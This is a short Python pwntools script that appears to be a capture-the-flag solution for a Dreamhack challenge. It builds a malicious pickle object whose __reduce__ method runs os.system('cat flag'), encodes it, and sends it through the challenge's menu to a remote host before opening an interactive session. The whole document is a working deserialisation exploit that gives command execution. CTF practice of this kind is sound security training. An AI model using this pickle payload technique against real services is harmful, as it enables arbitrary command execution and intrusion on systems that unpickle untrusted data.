from pwn import *
import pickle
import os

class Payload:
    def __reduce__(self):
        return (os.system, ('cat flag',))

payload = pickle.dumps(Payload())
payload = payload.decode('utf-16-le')

def main():
    HOST, PORT = 'host3.dreamhack.games', 21831
    # r = process(['python3', 'pizza.py'])
    r = remote(HOST, PORT)

    r.sendlineafter(b'> ', b'A')
    r.sendlineafter(b'> ', b'1')
    r.sendlineafter(b'.\n', b'A')
    r.sendlineafter(b'> ', b'2')
    r.sendlineafter(b'!\n', payload.encode())
    r.sendlineafter(b'> ', b'3')
    
    r.interactive()

main()